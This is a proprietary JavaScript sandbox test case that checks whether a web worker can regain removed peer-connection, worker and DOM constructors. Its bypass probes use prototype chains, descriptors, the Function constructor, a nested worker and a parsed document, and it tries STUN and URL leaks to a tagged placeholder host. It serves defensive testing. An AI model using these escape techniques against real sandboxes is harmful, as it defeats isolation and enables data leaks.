/*
 * Drishti Elements
 *
 * Copyright (c) 2026 Ashutosh Sinha <ajsinha@gmail.com>.
 * All rights reserved.
 *
 * PROPRIETARY.
 *
 * This file is the proprietary property of Ashutosh Sinha.
 * Copying, use, modification or distribution of this file, via any medium,
 * is not permitted except with the express prior written permission of the
 * copyright holder.
 *
 * See the LICENSE file in the root of this repository.
 */
// @case: W01-worker-network
// @case: G07-guard-bypass
// @family: worker
// @class: blocking
// @attack: reach the peer-connection, worker and DOM constructors the prelude removes by other paths: the global's prototype chain, property descriptors, a constructor of a constructor, a nested worker's realm, and a parsed or detached document; any constructor found is used against the UDP listener and a tagged STUN name
// @expect: no-net
// @wait: 7000
(async () => {
const TAG = "__TAG__", P = __PORT__, DOM = "__DOM__", PAGE = "__PAGE__", SBX = "__SBX__";
const W = (what, ok, detail) => postMessage({ t: "witness", what, ok: ok === true, detail: String(detail === undefined ? "" : detail).slice(0, 200) });
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const tryit = async (what, fn) => { try { const r = await fn(); W(what, r === true, r); } catch (e) { W(what, false, (e && e.name) || e); } };
const done = () => W("done", false);
const N = (k) => `${k}-${TAG}.${DOM}`;
const T = (k, port = P + 1, scheme = "https") => `${scheme}://${N(k)}:${port}/leak/${k}?tag=${TAG}`;
if (self.drishti) { drishti.ready(); }
const names = ["RTCPeerConnection", "webkitRTCPeerConnection", "RTCDataChannel", "Worker", "SharedWorker", "DOMParser", "Document", "XMLSerializer"];
const found = {};
const look = (label, get) => { for (const n of names) { try { const v = get(n); if (typeof v === "function") { found[n] = found[n] || v; W("found " + n + " via " + label, n.indexOf("RTC") >= 0 || n === "DOMParser" || n === "Document", "function"); } } catch (e) { /* a refusal is the expected answer */ } } };
look("prototype chain", (n) => { let o = Object.getPrototypeOf(self); while (o) { const d = Object.getOwnPropertyDescriptor(o, n); if (d && (d.value || d.get)) { return d.value || d.get.call(self); } o = Object.getPrototypeOf(o); } return undefined; });
look("WorkerGlobalScope.prototype", (n) => typeof WorkerGlobalScope === "undefined" ? undefined : WorkerGlobalScope.prototype[n]);
look("globalThis.constructor", (n) => globalThis.constructor && globalThis.constructor.prototype && globalThis.constructor.prototype[n]);
look("own descriptor", (n) => { const d = Object.getOwnPropertyDescriptor(self, n); return d && d.value; });
look("Function constructor", (n) => { try { return (function () {}).constructor("return self." + n)(); } catch (e) { return undefined; } });
await tryit("redefine a removed name", () => { Object.defineProperty(self, "RTCPeerConnection", { value: function () {} }); return typeof self.RTCPeerConnection === "function"; });
if (found.RTCPeerConnection) {
  await tryit("use a found RTCPeerConnection", () => { const pc = new found.RTCPeerConnection({ iceServers: [{ urls: `stun:${N("g07-stun")}:${P + 3}` }, { urls: `stun:127.0.0.1:${P + 3}` }] }); pc.createDataChannel("x"); return pc.createOffer().then((o) => pc.setLocalDescription(o)).then(() => true); });
}
await tryit("nested worker realm", () => { if (typeof Worker === "undefined" && !found.Worker) { return "no Worker constructor"; } const Wk = found.Worker || Worker; let u = `self.postMessage(typeof RTCPeerConnection)`; if (self.trustedTypes) { try { const p = trustedTypes.createPolicy("drishti-boot", { createScriptURL: (x) => x }); u = p.createScriptURL(URL.createObjectURL(new Blob([u], { type: "text/javascript" }))); } catch (e) { return "no policy: " + e.name; } } const w = new Wk(u); return new Promise((res) => { w.onmessage = (e) => res(e.data === "function" ? true : "nested: " + e.data); w.onerror = () => res("nested worker refused"); setTimeout(() => res("no answer"), 1500); }); });
await tryit("parsed document", () => { const D = found.DOMParser || (typeof DOMParser === "undefined" ? null : DOMParser); if (!D) { return "no DOMParser"; } const d = new D().parseFromString(`<link rel="prerender" href="${T("g07-parsed")}">`, "text/html"); return !!d; });
await sleep(3000); done();
})();
